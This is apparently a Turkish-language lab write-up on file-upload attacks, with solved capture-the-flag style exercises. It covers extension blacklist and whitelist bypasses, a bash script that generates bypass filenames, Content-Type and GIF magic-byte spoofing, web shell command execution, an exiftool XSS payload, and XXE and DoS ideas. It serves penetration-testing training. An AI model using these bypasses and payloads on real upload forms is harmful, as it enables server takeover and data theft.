Kod, yüklenen dosya adından ($fileName) dosya uzantısını ($extension) alıyor ve ardından bunu blacklisted uzantılar listesiyle ($blacklist) karşılaştırıyor. Ancak, bu doğrulama yönteminin büyük bir kusuru vardır. Diğer birçok uzantı bu listeye dahil edilmediğinden, kapsamlı değildir ve yüklendikleri takdirde backend sunucuda PHP kodunu çalıştırmak için kullanılabilirler.

İpucu: Yukarıdaki karşılaştırma da büyük/küçük harfe duyarlıdır ve yalnızca küçük harfli uzantıları dikkate alır. Windows Sunucularında dosya adları büyük/küçük harfe duyarlı değildir, bu nedenle karışık harfli (örn. pHp) bir php yüklemeyi deneyebiliriz, bu da blacklist’i atlayabilir ve yine de bir PHP betiği olarak çalışabilir.

Öyleyse, blacklist’i atlamak ve bir PHP dosyası yüklemek için bu zayıflıktan yararlanmayı deneyelim.

## Fuzzing Extensions

Web uygulaması dosya uzantısını test ediyor gibi göründüğünden, ilk adımımız yükleme işlevini potansiyel uzantıların bir listesiyle fuzzlamak ve hangilerinin önceki hata mesajını döndürdüğünü görmektir. Bir hata mesajı döndürmeyen, farklı bir mesaj döndüren veya dosyayı yüklemeyi başaran herhangi bir yükleme isteği, izin verilen bir dosya uzantısını gösterebilir.

Fuzzing taramamızda kullanabileceğimiz birçok uzantı listesi vardır. PayloadsAllTheThings, [PHP](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst) ve .[NET](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP) web uygulamaları için uzantı listeleri sağlar. Ayrıca yaygın [Web Uzantılarının SecLists](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt) listesini de kullanabiliriz.

Fuzzing taramamız için yukarıdaki listelerden herhangi birini kullanabiliriz. Bir PHP uygulamasını test ettiğimiz için yukarıdaki PHP listesini indirip kullanacağız. Ardından, Burp Geçmişi’nden /upload.php’ye yaptığımız son isteği bulabilir, üzerine sağ tıklayabilir ve Intruder’a Gönder’i seçebiliriz. Pozisyonlar sekmesinden, otomatik olarak ayarlanmış pozisyonları temizleyebilir ve ardından filename=”HTB.php” içindeki .php uzantısını seçebilir ve bunu bir fuzzing pozisyonu olarak eklemek için Add düğmesine tıklayabiliriz:

Bu saldırı için dosya içeriğini saklayacağız, çünkü biz sadece dosya uzantılarını fuzzing ile ilgileniyoruz. Son olarak, PHP uzantıları listesini Payloads sekmesinde Payload Options altında yukarıdan yükleyebiliriz. Dosya uzantısından önce (.) kodlamasını önlemek için URL Kodlaması seçeneğinin işaretini de kaldıracağız. Bu yapıldıktan sonra, blacklist’te olmayan dosya uzantılarını fuzzing’e başlatmak için Attack’i Başlat’a tıklayabiliriz:

Sonuçları Uzunluğa göre sıralayabiliriz ve Content-Length (193) değerine sahip tüm isteklerin uzantı doğrulamasını geçtiğini ve hepsinin File successfully uploaded (Dosya başarıyla yüklendi) şeklinde yanıt verdiğini görebiliriz. Buna karşılık, geri kalanlar Uzantıya izin verilmediğini belirten bir hata mesajıyla yanıt verdi.

## Non-Blacklisted Extensions

Şimdi, yukarıdaki izin verilen uzantılardan herhangi birini kullanarak bir dosya yüklemeyi deneyebiliriz ve bunlardan bazıları PHP kodunu çalıştırmamıza izin verebilir. Tüm uzantılar tüm web sunucusu yapılandırmalarında çalışmayacaktır, bu nedenle PHP kodunu başarıyla çalıştıran bir uzantı elde etmek için birkaç uzantı denememiz gerekebilir.

PHP web sunucularının genellikle kod çalıştırma hakları için izin verdiği .phtml uzantısını kullanalım. Saldırgan sonuçlarında isteğine sağ tıklayabilir ve Repeater’a Gönder’i seçebiliriz. Şimdi tek yapmamız gereken, dosya adını .phtml uzantısını kullanacak şekilde değiştirerek ve içeriği bir PHP web shell’i olarak değiştirerek önceki iki bölümde yaptıklarımızı tekrarlamaktır:

Gördüğümüz gibi, dosyamız gerçekten de yüklenmiş görünüyor. Son adım, önceki bölümde gördüğümüz gibi resim yükleme dizini (profile\_images) altında olması gereken yükleme dosyamızı ziyaret etmektir. Ardından, blacklist’i başarıyla atlattığımızı ve web shell’imizi yüklediğimizi doğrulayacak bir komut çalıştırmayı test edebiliriz:

## Makine Çözümü -5

Soru : Blacklist’te olmayan ve web sunucusunda PHP kodunu çalıştırabilen bir uzantı bulmaya çalışın ve bunu “/flag.txt” dosyasını okumak için kullanın

1- İsteği yakalayıp İntruder ile bir uzantı salrıısı yaptık ve .phar uzantısının blacklist’den atladığını testpit ettik.

2- Web shellimizi .phar uzantısı şeklinde yollayalım .

3- Web shellimize deneme amaçlı kod çalıştıralım . (?cmd=id)

4- Bayrağımızın nerede olduğunu tespit edelim. (find / -name flag.txt)

5- Son olarak bayrağımızı cat ile okulayalim .

## Whitelist Filters

Önceki bölümde tartışıldığı gibi, diğer dosya uzantısı doğrulama türü, izin verilen dosya uzantılarının bir whitelist’ini kullanmaktır. Whitelist genellikle blacklist’ten daha güvenlidir. Web sunucusu yalnızca belirtilen uzantılara izin verir ve listenin yaygın olmayan uzantıları kapsayacak şekilde kapsamlı olması gerekmez.

Yine de blacklist ve whitelist için farklı kullanım durumları vardır. Blacklist, yükleme işlevinin çok çeşitli dosya türlerine izin vermesi gereken durumlarda (örneğin Dosya Yöneticisi) yararlı olabilirken, whitelist genellikle yalnızca birkaç dosya türüne izin verilen yükleme işlevlerinde kullanılır. Her ikisi birlikte de kullanılabilir.

## Uzantıları WhiteList’e Alma

Bu bölümdeki alıştırmaya başlayalım ve .phtml gibi yaygın olmayan bir PHP uzantısını yüklemeyi deneyelim ve önceki bölümde yaptığımız gibi yükleyip yükleyemeyeceğimizi görelim:

Yalnızca resimlere izin verildiğini belirten bir mesaj aldığımızı görüyoruz; bu, web uygulamalarında engellenmiş bir uzantı türü görmekten daha yaygın olabilir. Bununla birlikte, hata mesajları her zaman hangi doğrulama biçiminin kullanıldığını yansıtmaz, bu nedenle daha önce kullandığımız kelime listesini kullanarak önceki bölümde yaptığımız gibi izin verilen uzantıları fuzz etmeye çalışalım:

PHP uzantılarının tüm varyasyonlarının engellendiğini görebiliriz (örn. php5, php7, phtml). Ancak, kullandığımız kelime listesi engellenmeyen ve başarıyla yüklenen diğer ‘kötü amaçlı’ uzantıları da içeriyordu. Şimdi bu uzantıları nasıl yükleyebildiğimizi ve hangi durumlarda back-end sunucuda PHP kodu çalıştırmak için bunları kullanabileceğimizi anlamaya çalışalım.

Aşağıda bir dosya uzantısı whitelist testi örneği yer almaktadır:

```
$fileName = basename($_FILES["uploadFile"]["name"]);
if (!preg_match('^.*\.(jpg|jpeg|png|gif)', $fileName)) {
    echo "Only images are allowed";
    die();
}
```
Betikte, dosya adının whitelisted resim uzantılarını içerip içermediğini test etmek için bir Düzenli İfade (regex) kullanıldığını görüyoruz. Buradaki sorun regex’in içinde yatıyor, çünkü sadece dosya adının uzantıyı içerip içermediğini kontrol ediyor, gerçekten uzantıyla bitip bitmediğini kontrol etmiyor. Birçok geliştirici, regex kalıplarının zayıf bir şekilde anlaşılması nedeniyle bu tür hatalar yapar.

Şimdi, PHP scriptlerini yüklemek için bu testleri nasıl atlayabileceğimizi görelim.

## Double Extensions

Kod yalnızca dosya adının bir resim uzantısı içerip içermediğini test eder; regex testini geçmenin basit bir yöntemi Double Extensions kullanmaktır. Örneğin, .jpg uzantısına izin veriliyorsa, bunu yüklediğimiz dosya adına ekleyebilir ve dosya adımızı yine de .php ile bitirebiliriz (örn. shell.jpg.php), bu durumda PHP kodunu çalıştırabilen bir PHP betiği yüklemeye devam ederken whitelist testini geçebilmemiz gerekir.

Normal bir yükleme isteğine müdahale edelim ve dosya adını (shell.jpg.php) olarak değiştirelim ve içeriğini bir web shell’i olarak değiştirelim:

Şimdi, yüklenen dosyayı ziyaret edip bir komut göndermeyi denersek, gerçekten de sistem komutlarını başarıyla yürüttüğünü görebiliriz, yani yüklediğimiz dosya tamamen çalışan bir PHP betiğidir:

Ancak, bazı web uygulamaları daha önce de belirtildiği gibi aşağıdaki gibi katı bir regex kalıbı kullanabileceğinden, bu her zaman işe yaramayabilir:

`if (!preg_match('/^.*\.(jpg|jpeg|png|gif)$/', $fileName)) { ...SNIP... }`
Bu kalıp yalnızca son dosya uzantısını dikkate almalıdır, çünkü son (.) işaretine kadar olan her şeyi eşleştirmek için (^.\*\.) kullanır ve ardından yalnızca dosya adını sonlandıran uzantıları eşleştirmek için sonda ($) kullanır. Dolayısıyla, yukarıdaki saldırı işe yaramayacaktır. Bununla birlikte, bazı istismar teknikleri bu kalıbı atlamamıza izin verebilir, ancak çoğu yanlış yapılandırmalara veya eski sistemlere dayanır.

## Reverse Double Extension

Bazı durumlarda, dosya yükleme işlevinin kendisi güvenlik açığı oluşturmayabilir, ancak web sunucusu yapılandırması güvenlik açığına yol açabilir. Örneğin, bir kuruluş dosya yükleme işlevine sahip açık kaynaklı bir web uygulaması kullanabilir. Dosya yükleme işlevi yalnızca dosya adındaki son uzantıyla eşleşen katı bir regex kalıbı kullansa bile, kuruluş web sunucusu için güvenli olmayan yapılandırmalar kullanabilir.

Örneğin, Apache2 web sunucusu için /etc/apache2/mods-enabled/php7.4.conf aşağıdaki yapılandırmayı içerebilir:

```
<FilesMatch ".+\.ph(ar|p|tml)">
    SetHandler application/x-httpd-php
</FilesMatch>
```
Yukarıdaki yapılandırma, web sunucusunun PHP kodunun yürütülmesine izin vereceği dosyaları belirleme yöntemidir. .phar, .php ve .phtml ile eşleşen bir regex kalıbı içeren bir whitelist belirler. Ancak, bu regex kalıbı ($) ile bitirmeyi unutursak daha önce gördüğümüz hataya sahip olabilir. Bu gibi durumlarda, yukarıdaki uzantıları içeren herhangi bir dosya PHP uzantısı ile bitmese bile PHP kodunun yürütülmesine izin verilecektir. Örneğin, (shell.php.jpg) dosya adı (.jpg) ile bittiği için daha önceki whitelist testini geçmelidir ve adında (.php) içerdiği için yukarıdaki yanlış yapılandırma nedeniyle PHP kodunu çalıştırabilecektir.

Normal bir resim yükleme isteğini engellemeye çalışalım ve sıkı whitelist testini geçmek için yukarıdaki dosya adını kullanalım:

Şimdi, yüklenen dosyayı ziyaret edebilir ve bir komut çalıştırmayı deneyebiliriz:

Gördüğümüz gibi, sıkı whitelist testini başarıyla atlattık ve PHP kodunu çalıştırmak ve sunucu üzerinde kontrol kazanmak için web sunucusu yanlış yapılandırmasından yararlandık.

## Character Injection

Son olarak, Character Injection yoluyla bir whitelist doğrulama testini atlamanın başka bir yöntemini tartışalım. Web uygulamasının dosya adını yanlış yorumlamasına ve yüklenen dosyayı bir PHP betiği olarak çalıştırmasına neden olmak için son uzantıdan önce veya sonra birkaç karakter enjekte edebiliriz.

Aşağıda enjekte etmeyi deneyebileceğimiz karakterlerden bazıları verilmiştir:

- `%20`
- `%0a`
- `%00`
- `%0d0a`
- `/`
- `.\`
- `.`
- `…`
- `:`

Her karakterin, web uygulamasını dosya uzantısını yanlış yorumlaması için kandırabilecek özel bir kullanım durumu vardır. Örneğin, (shell.php%00.jpg) PHP web sunucusunun dosya adını (%00)’den sonra bitirmesine ve beyaz listeyi geçmeye devam ederken (shell.php) olarak saklamasına neden olduğu için 5.X veya önceki sürümlere sahip PHP sunucularında çalışır. Aynısı, izin verilen dosya uzantısından önce iki nokta üst üste (:) enjekte edilerek Windows sunucusunda barındırılan web uygulamaları için de kullanılabilir (örn. shell.aspx:.jpg), bu da dosyayı (shell.aspx) olarak yazmalıdır. Benzer şekilde, diğer karakterlerin her birinin, tür doğrulama testini atlayarak bir PHP betiği yüklememize izin verebilecek bir kullanım durumu vardır.

Dosya adının tüm permütasyonlarını üreten küçük bir bash betiği yazabiliriz, burada yukarıdaki karakterler hem PHP hem de JPG uzantılarından önce ve sonra aşağıdaki gibi enjekte edilecektir:

```
for char in '%20' '%0a' '%00' '%0d0a' '/' '.\\' '.' '…' ':'; do
    for ext in '.php' '.phps'; do
        echo "shell$char$ext.jpg" >> wordlist.txt
        echo "shell$ext$char.jpg" >> wordlist.txt
        echo "shell.jpg$char$ext" >> wordlist.txt
        echo "shell.jpg$ext$char" >> wordlist.txt
    done
done
```
Bu özel kelime listesiyle, Burp Intruder ile daha önce yaptıklarımıza benzer bir fuzzing taraması yapabiliriz. Back-end veya web sunucusu güncel değilse veya belirli yanlış yapılandırmalara sahipse, oluşturulan dosya adlarından bazıları beyaz liste testini atlayabilir ve PHP kodunu çalıştırabilir.

Alıştırma yapın: Daha fazla dosya adı permütasyonu oluşturmak için yukarıdaki betiğe daha fazla PHP uzantısı eklemeyi deneyin, ardından oluşturulan dosya adlarından hangilerinin yüklenebileceğini ve hangilerinin yüklendikten sonra PHP kodunu çalıştırabileceğini görmek için oluşturulan kelime listesi ile yükleme işlevini fuzzlayın.

## Makine Çözümü -6

Soru : Bu makine , istenmeyen uzantıları engellemek ve yalnızca görüntü uzantılarına izin vermek için bir blacklist ve bir whitelist testi kullanır. Bir PHP betiği yüklemek ve “/flag.txt” dosyasını okumak için kod çalıştırmak üzere her ikisini de atlamaya çalışın.

1- Öncelikle bir wordlist oluşturalım . Bu wordlisti otomatik oluşturmak için aşağıdaki bash betiğini kullandım . Fakat 2 den fazla uzantı girince betik saçmalıyordu . Bunun için “phpt” ve “php8” yazan yerleri sürekli değiştirerek wordliste ekleme yaparak wordlistin payload’ını genişlettim .

2- İsteği yakalayıp intruder’da brute-force bıraktıktan sonra bir kaç olumlu sonuç geldi .

3- Lenght değeri 193 olanlar istekleri hedef sisteme ulaşıyordu fakat ?cmd=id komutuna 4xx hatalarını alıyorum . Başka bir taktik deneyerek . Şu payloadın çalıştığını keşfettim . (phar.jpg)

4- ?cmd=id ile komut çalıştıralım .

5- Kodumuz çalışıyor /flag.txt dosyamızı okuyalım . (Eğer flag.txt dosyası bulunduğumuz dizinde değilse find komutu ile aramamız gerekebilir fakat bu makine ‘da öyle bir durum söz konusu değil.)

## Type Filters

Şimdiye kadar, yalnızca dosya adındaki dosya uzantısını dikkate alan tür filtreleriyle uğraştık. Ancak, önceki bölümde gördüğümüz gibi, resim uzantılarıyla bile (örn. shell.php.jpg) back-end sunucu üzerinde kontrol elde edebiliriz. Ayrıca, başka saldırılar gerçekleştirmek için izin verilen bazı uzantıları (örn. SVG) kullanabiliriz. Tüm bunlar, dosya yükleme saldırılarını önlemek için yalnızca dosya uzantısını test etmenin yeterli olmadığını göstermektedir.

Bu nedenle birçok modern web sunucusu ve web uygulaması, belirtilen türle eşleştiğinden emin olmak için yüklenen dosyanın içeriğini de test eder. Uzantı filtreleri çeşitli uzantıları kabul edebilirken, içerik filtreleri genellikle tek bir kategori belirtir (örneğin, resimler, videolar, belgeler), bu nedenle genellikle blacklist veya whitelist kullanmazlar. Bunun nedeni, web sunucularının dosya içerik türünü kontrol etmek için işlevler sağlaması ve genellikle belirli bir kategoriye girmesidir.

Dosya içeriğini doğrulamak için iki yaygın yöntem vardır: **Content-Type Header** veya **File Content**. Her bir filtreyi nasıl tanımlayabileceğimizi ve her ikisini de nasıl atlayabileceğimizi görelim.

## Content-Type

Bu bölümündeki alıştırmaya başlayalım ve bir PHP script’i yüklemeye çalışalım:

Yalnızca resimlere izin verildiğini belirten bir mesaj aldığımızı görüyoruz. Hata mesajı devam ediyor ve önceki bölümlerde öğrendiğimiz bazı hileleri denesek bile dosyamız yüklenemiyor. Dosya adını shell.jpg.phtml veya shell.php.jpg olarak değiştirirsek, hatta shell.jpg’i bir web shell içeriğiyle kullanırsak, yüklememiz başarısız olacaktır. Dosya uzantısı hata mesajını etkilemediğinden, web uygulaması dosya içeriğini tür doğrulaması için test ediyor olmalıdır. Daha önce de belirtildiği gibi, bu **Content-Type** Başlığında ya da **File Content’te** olabilir.

Aşağıda, bir PHP web uygulamasının dosya türünü doğrulamak için Content-Type başlığını nasıl test ettiğine dair bir örnek verilmiştir:

```
$type = $_FILES['uploadFile']['type'];
if (!in_array($type, array('image/jpg', 'image/jpeg', 'image/png', 'image/gif'))) {
    echo "Only images are allowed";
    die();
}
```
Kod, yüklenen dosyanın Content-Type başlığından ($type) değişkenini ayarlar. Tarayıcılarımız, dosya seçici iletişim kutusu aracılığıyla bir dosya seçerken Content-Type başlığını otomatik olarak ayarlar ve genellikle dosya uzantısından türetilir. Ancak, tarayıcılarımız bunu ayarladığından, bu işlem client-side bir işlemdir ve algılanan dosya türünü değiştirmek ve potansiyel olarak tür filtresini atlamak için bunu manipüle edebiliriz.

Hangi türlere izin verildiğini görmek için Burp Intruder aracılığıyla SecLists’in [Content-Type Wordlist’i](https://github.com/danielmiessler/SecLists/blob/master/Miscellaneous/web/content-type.txt) ile Content-Type başlığını fuzzing yaparak başlayabiliriz. Ancak, mesaj bize yalnızca görüntülere izin verildiğini söyler, bu nedenle taramamızı görüntü türleriyle sınırlayabiliriz, bu da kelime listesini yalnızca 45 türe indirir (başlangıçta yaklaşık 700'e kıyasla). Bunu aşağıdaki şekilde yapabiliriz:

```
M1R4CKCK@htb[/htb]$ wget https://raw.githubusercontent.com/danielmiessler/SecLists/master/Miscellaneous/web/content-type.txt
M1R4CKCK@htb[/htb]$ cat content-type.txt | grep 'image/' > image-content-types.txt
```
Basitlik adına, sadece bir resim türü seçelim (örn. image/jpg), sonra yükleme isteğimizi durduralım ve Content-Type başlığını buna değiştirelim:

Bu sefer File successfully uploaded (Dosya başarıyla yüklendi) sonucunu alırız ve dosyamızı ziyaret edersek başarıyla yüklendiğini görürüz:

Not: Bir dosya yükleme HTTP isteğinde, biri ekli dosya için (altta) ve diğeri isteğin tamamı için (üstte) olmak üzere iki Content-Type başlığı bulunur. Genellikle dosyanın Content-Type başlığını değiştirmemiz gerekir, ancak bazı durumlarda istek yalnızca ana Content-Type başlığını içerir (örneğin, yüklenen içerik POST verisi olarak gönderilmişse), bu durumda ana Content-Type başlığını değiştirmemiz gerekir.

## MIME-Type

İkinci ve daha yaygın olan dosya içeriği doğrulama türü, yüklenen dosyanın MIME-Type’ını test etmektir. Multipurpose Internet Mail Extensions (MIME), genel formatı ve bayt yapısı aracılığıyla bir dosyanın türünü belirleyen bir internet standardıdır.

Bu genellikle [Dosya İmzası](https://en.wikipedia.org/wiki/List_of_file_signatures) veya [Magic Bytes](https://opensource.apple.com/source/file/file-23/file/magic/magic.mime) içeren dosya içeriğinin ilk birkaç baytı incelenerek yapılır. Örneğin, bir dosya (GIF87a veya GIF89a) ile başlıyorsa, bu onun bir GIF görüntüsü olduğunu gösterirken, düz metinle başlayan bir dosya genellikle bir Metin dosyası olarak kabul edilir. Herhangi bir dosyanın ilk baytlarını GIF sihirli baytları olarak değiştirirsek, geri kalan içeriği veya uzantısı ne olursa olsun MIME türü GIF görüntüsü olarak değiştirilir.

İpucu: Diğer birçok görüntü türünün dosya imzaları yazdırılamayan baytlardan oluşurken, bir GIF görüntüsü ASCII yazdırılabilir baytlarla başlar (yukarıda gösterildiği gibi), bu nedenle taklit edilmesi en kolay olanıdır. Ayrıca, GIF8 dizesi her iki GIF imzası arasında ortak olduğundan, genellikle bir GIF görüntüsünü taklit etmek için yeterlidir.

Bunu göstermek için basit bir örnek verelim. Unix sistemlerindeki file komutu, dosya türünü MIME tipini kullanarak bulur. İçinde metin olan basit bir dosya oluşturursak, aşağıdaki gibi bir metin dosyası olarak kabul edilecektir:

```
M1R4CKCK@htb[/htb]$ echo "this is a text file" > text.jpg 
M1R4CKCK@htb[/htb]$ file text.jpg 
text.jpg: ASCII text
```
Gördüğümüz gibi, uzantısı .jpg olmasına rağmen dosyanın MIME türü ASCII metindir. Ancak, dosyanın başına GIF8 yazarsak, uzantısı hala .jpg olsa bile, bunun yerine bir GIF görüntüsü olarak kabul edilecektir:

```
M1R4CKCK@htb[/htb]$ echo "GIF8" > text.jpg 
M1R4CKCK@htb[/htb]$file text.jpg
text.jpg: GIF image data
```
Web sunucuları da dosya türlerini belirlemek için bu standardı kullanabilir ve bu genellikle dosya uzantısını test etmekten daha doğrudur. Aşağıdaki örnek, bir PHP web uygulamasının yüklenen bir dosyanın MIME türünü nasıl test edebileceğini göstermektedir:

```
$type = mime_content_type($_FILES['uploadFile']['tmp_name']);
if (!in_array($type, array('image/jpg', 'image/jpeg', 'image/png', 'image/gif'))) {
    echo "Only images are allowed";
    die();
}
```
Gördüğümüz gibi, MIME türleri Content-Type başlıklarında bulunanlara benzer, ancak PHP bir dosyanın MIME türünü almak için mime\_content\_type() işlevini kullandığından kaynakları farklıdır. Son saldırımızı tekrarlayalım, ama şimdi hem Content-Type başlığını hem de MIME türünü test eden bir alıştırma yapalım:

İsteğimizi ilettiğimizde, Yalnızca resimlere izin verilir hata mesajını aldığımızı fark ediyoruz. Şimdi, dosya uzantımızı .php olarak tutarken bir GIF görüntüsünü taklit etmeye çalışmak için PHP kodumuzun önüne GIF8 eklemeyi deneyelim, böylece PHP kodunu ne olursa olsun çalıştıracaktır:

Bu sefer File successfully uploaded komutunu alıyoruz ve dosyamız sunucuya başarıyla yükleniyor:

Şimdi yüklediğimiz dosyayı ziyaret edebiliriz ve sistem komutlarını başarıyla yürütebildiğimizi göreceğiz:

Not: Komut çıktısının GIF8 ile başladığını görüyoruz, çünkü bu GIF sihirli baytlarını taklit etmek için PHP betiğimizdeki ilk satırdı ve şimdi PHP kodumuz çalıştırılmadan önce düz metin olarak çıktılanıyor.

Bu bölümde tartışılan iki yöntemin bir kombinasyonunu kullanabiliriz, bu da bazı daha sağlam içerik filtrelerini atlamamıza yardımcı olabilir. Örneğin, izin verilmeyen bir Content-Type ile bir Allowed MIME tipi, izin verilmeyen bir uzantı ile bir Allowed MIME/Content-Type veya izin verilen bir uzantı ile bir Disallowed MIME/Content-Type kullanmayı deneyebiliriz. Benzer şekilde, web sunucusunun kafasını karıştırmak için başka kombinasyonlar ve permütasyonlar deneyebilir ve kod güvenliği düzeyine bağlı olarak çeşitli filtreleri atlatabiliriz.

## Makine Çözümü -7

Soru : Yukarıdaki sunucu, yüklenen dosyanın bir resim olduğundan emin olmak için **Client-Side, Blacklist, Whitelist, Content-Type ve MIME-Type** filtrelerini kullanır. Bu filtreleri aşmak ve bir PHP dosyası yüklemek ve “/flag.txt” adresindeki bayrağı okumak için şu ana kadar öğrendiğiniz tüm saldırıları birleştirmeye çalışın

Cevap :

1- İlk olarak **Content-Type:** filtresini atlamak için brute force atak ile kabul edilebilir bir parametre bulmamız lazım . Web sitesi Gif kabul eden bir Content-Type parametresini (**image/gif)** keşfettik. Ayrıca hedef web sitesi magic bytes kontrolü yaptığı için ayrıca gif dosyaları GIF8 ile başladığı için bu şekilde test etmemiz gerekiyor.

2- Content type ve MIME-Type filterini atladık şimdi sırada blacklist ve whitelist filterlerini nasıl atlayacağız ? Hedef sisteme bir brute-force saldırısı ile kabul edilebilir uzantıları tespit edelim . Çalışan .phar uzantısını keşfettik fakat bu blacklisti atlasa bile whitelist’e takılıyor . Bunun için whitelist’i geçmek için önceki konularda bahsedilen taktiği kullanalım . (gif.phar)

3- Web shell’imizi yüklemeyi başardık şimdi flag.txt dosyamızı okuyalım .

4- Özetlemek gerekirse.

Content Type : image/gif

MIME-Type : GIF8

Blacklist: .phar

Whitelist : gif.phar

İle Hedef sistemin savunma mekanizmasını atladık .

## Sınırlı Dosya Yükleme

Şimdiye kadar, bu modülün bu seviyedeki ana odak noktası olan savunmasız bir web uygulaması aracılığıyla rastgele dosya yüklemeleri elde etmek için filtre atlamaları ile uğraştık. Zayıf filtrelere sahip dosya yükleme formları rastgele dosya yüklemek için kullanılabilirken, bazı yükleme formları tartıştığımız tekniklerle istismar edilemeyebilecek güvenli filtrelere sahiptir. Bununla birlikte, yalnızca belirli dosya türlerini yüklememize izin veren sınırlı (yani keyfi olmayan) bir dosya yükleme formuyla uğraşıyor olsak bile, web uygulamasına bazı saldırılar gerçekleştirebiliriz.

SVG, HTML, XML ve hatta bazı resim ve belge dosyaları gibi belirli dosya türleri, bu dosyaların kötü amaçlı sürümlerini yükleyerek web uygulamasına yeni güvenlik açıkları eklememize izin verebilir. Bu nedenle, izin verilen dosya uzantılarını fuzzing yapmak, herhangi bir dosya yükleme saldırısı için önemli bir alıştırmadır. Web sunucusunda hangi saldırıların gerçekleştirilebileceğini keşfetmemizi sağlar. Şimdi bu saldırılardan bazılarını inceleyelim.

## XSS

Birçok dosya türü, kötü niyetle hazırlanmış sürümlerini yükleyerek web uygulamasına bir Stored XSS güvenlik açığı eklememize izin verebilir.

En temel örnek, bir web uygulamasının **HTML** dosyalarını yüklememize izin vermesidir. HTML dosyaları kod (örn. PHP) çalıştırmamıza izin vermese de, yüklenen HTML sayfasını ziyaret edenlere bir XSS veya CSRF saldırısı gerçekleştirmek için içlerine JavaScript kodu yerleştirmek mümkün olabilir. Hedef, güvendiği bir web sitesinden bir bağlantı görürse ve web sitesi HTML belgelerinin yüklenmesine karşı savunmasızsa, bağlantıyı ziyaret etmeleri için onları kandırmak ve saldırıyı makinelerine taşımak mümkün olabilir.

XSS saldırılarına bir başka örnek de bir resmin yüklendikten sonra **meta verilerini görüntüleyen web uygulamalarıdır**. Bu tür web uygulamaları için, Comment veya Artist parametreleri gibi ham metin kabul eden Metadata parametrelerinden birine aşağıdaki gibi bir XSS payload’u ekleyebiliriz:

`exiftool -Comment=' "><img src=1 onerror=alert(window.origin)>' HTB.jpg`
Comment parametresinin XSS payload’umuz için güncellendiğini görebiliriz. Resmin meta verileri görüntülendiğinde, XSS payload’u tetiklenmeli ve XSS saldırısını gerçekleştirmek için JavaScript kodu çalıştırılmalıdır. Ayrıca, görüntünün MIME-Tipini text/html olarak değiştirirsek, bazı web uygulamaları görüntüyü bir görüntü yerine bir HTML belgesi olarak gösterebilir, bu durumda meta veriler doğrudan görüntülenmese bile XSS payload’u tetiklenir.

Son olarak, XSS saldırıları diğer birçok saldırıyla birlikte SVG görüntüleriyle de gerçekleştirilebilir. Ölçeklenebilir Vektör Grafikleri (SVG) görüntüleri XML tabanlıdır ve tarayıcının bir görüntü haline getirdiği 2D vektör grafiklerini tanımlarlar. Bu nedenle, XML verilerini bir XSS payload’u içerecek şekilde değiştirebiliriz. Örneğin, HTB.svg dosyasına aşağıdakileri yazabiliriz:

Resmi web uygulamasına yükledikten sonra, resim her görüntülendiğinde XSS payload’u tetiklenecektir.

## XXE

Benzer saldırılar XXE istismarına yol açacak şekilde gerçekleştirilebilir. SVG görüntüleriyle, web uygulamasının kaynak kodunu ve sunucu içindeki diğer dahili belgeleri sızdırmak için kötü amaçlı XML verileri de ekleyebiliriz. Aşağıdaki örnek (/etc/passwd) içeriğini sızdıran bir SVG görüntüsü için kullanılabilir:

Yukarıdaki SVG görüntüsü yüklendiğinde ve görüntülendiğinde, XML belgesi işlenecek ve (/etc/passwd) bilgisini sayfaya yazdırmalı veya sayfa kaynağında göstermeliyiz. Benzer şekilde, web uygulaması XML belgelerinin yüklenmesine izin veriyorsa, XML verileri web uygulamasında görüntülendiğinde aynı payload aynı saldırıyı taşıyabilir.

etc/passwd gibi sistem dosyalarının okunması sunucu numaralandırması için çok faydalı olsa da, web uygulamasının kaynak dosyalarını okumamıza izin verdiği için web sızma testi için daha da önemli bir faydası olabilir. Kaynak koda erişim, Whitebox Penetrasyon Testi aracılığıyla web uygulamasında istismar edilecek daha fazla güvenlik açığı bulmamızı sağlayacaktır. File Upload istismarı için, yükleme dizinini bulmamıza, izin verilen uzantıları tanımlamamıza veya daha fazla istismar için kullanışlı olabilecek dosya adlandırma şemasını bulmamıza izin verebilir.

PHP web uygulamalarında kaynak kodunu okumak için XXE kullanmak için, SVG görüntümüzde aşağıdaki payload’u kullanabiliriz:

SVG görüntüsü görüntülendiğinde, kaynak kodunu okumak için kodunu çözebileceğimiz index.php’nin base64 kodlu içeriğini almalıyız.

XML verilerini kullanmak SVG görüntülerine özgü değildir, PDF, Word Belgeleri, PowerPoint Belgeleri gibi birçok belge türü tarafından da kullanılır. Tüm bu belgeler, biçimlerini ve yapılarını belirtmek için içlerinde XML verileri içerir. Bir web uygulamasının XXE’ye karşı savunmasız bir belge görüntüleyici kullandığını ve bu belgelerden herhangi birinin yüklenmesine izin verdiğini varsayalım. Bu durumda, XML verilerini kötü niyetli XXE öğelerini içerecek şekilde değiştirebilir ve back-end web sunucusuna blind bir XXE saldırısı yapabiliriz.

## DoS

Son olarak, birçok dosya yükleme güvenlik açığı web sunucusunda Hizmet Reddi (DOS) saldırısına yol açabilir.

Ayrıca, ZIP arşivleri gibi veri sıkıştırma kullanan dosya türleriyle bir Dekompresyon Bombası kullanabiliriz. Bir web uygulaması bir ZIP arşivini otomatik olarak açarsa, içinde iç içe geçmiş ZIP arşivleri içeren kötü amaçlı bir arşiv yüklemek mümkündür, bu da sonunda birçok Petabayt veriye yol açabilir ve back-end sunucusunda bir çökmeye neden olabilir.

Bir başka olası DoS saldırısı da JPG veya PNG gibi görüntü sıkıştırma kullanan bazı görüntü dosyalarına yönelik bir Pixel Flood saldırısıdır. Herhangi bir görüntü boyutunda (örneğin 500x500) herhangi bir JPG görüntü dosyası oluşturabilir ve ardından sıkıştırma verilerini manuel olarak değiştirerek (0xffff x 0xffff) boyutunda olduğunu söyleyebiliriz, bu da algılanan boyutu 4 Gigapiksel olan bir görüntü ile sonuçlanır. Web uygulaması görüntüyü göstermeye çalıştığında, tüm belleğini bu görüntüye ayırmaya çalışacak ve bu da back-end sunucunun çökmesine neden olacaktır.

Bu saldırılara ek olarak, back-end sunucusunda DoS’a neden olmak için birkaç yöntem daha deneyebiliriz. Bunun bir yolu aşırı büyük bir dosya yüklemektir, çünkü bazı yükleme formları yükleme dosya boyutunu sınırlamayabilir veya yüklemeden önce kontrol etmeyebilir, bu da sunucunun sabit diskini doldurabilir ve çökmesine veya önemli ölçüde yavaşlamasına neden olabilir.

